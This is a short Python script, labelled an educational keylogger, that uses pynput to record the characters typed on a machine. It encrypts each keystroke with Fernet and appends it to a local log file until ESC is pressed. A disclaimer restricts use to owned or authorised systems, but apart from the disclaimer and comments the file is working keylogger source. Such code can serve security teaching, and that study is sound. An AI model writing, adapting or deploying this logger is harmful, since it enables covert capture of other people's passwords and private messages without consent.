"""
Educational Keylogger Prototype
--------------------------------
This script is developed strictly for educational and authorized
cybersecurity research purposes.

Run ONLY on systems you own or have explicit permission to test.
Unauthorized use of keylogging software is illegal.
"""

from pynput.keyboard import Key, Listener
from cryptography.fernet import Fernet
import os

# ===================== CONFIGURATION =====================

KEY_FILE = "secret.key"
LOG_FILE = "encrypted_logs.enc"

# ===================== KEY MANAGEMENT =====================

def generate_key():
    """
    Generates a symmetric encryption key and stores it locally.
    This is for educational demonstration of secure key handling.
    """
    key = Fernet.generate_key()
    with open(KEY_FILE, "wb") as f:
        f.write(key)
    return key

def load_key():
    """
    Loads the encryption key from local storage.
    """
    if not os.path.exists(KEY_FILE):
        return generate_key()
    with open(KEY_FILE, "rb") as f:
        return f.read()

cipher = Fernet(load_key())

# ===================== LOGGING LOGIC =====================

def on_press(key):
    try:
        if hasattr(key, 'char') and key.char is not None:
            data = key.char
        else:
            if key == Key.space:
                data = " "
            elif key == Key.enter:
                data = "\n"
            else:
                return  # Skip other special keys

        encrypted = cipher.encrypt(data.encode())
        with open(LOG_FILE, "ab") as f:
            f.write(encrypted + b"\n")

    except Exception:
        pass

def on_release(key):
    # Kill switch — stops logging safely
    if key == Key.esc:
        print("ESC pressed. Stopping keylogger.")
        return False

# ===================== MAIN =====================

if __name__ == "__main__":
    print("Educational keylogger started.")
    print("Press ESC to stop logging.")

    with Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()
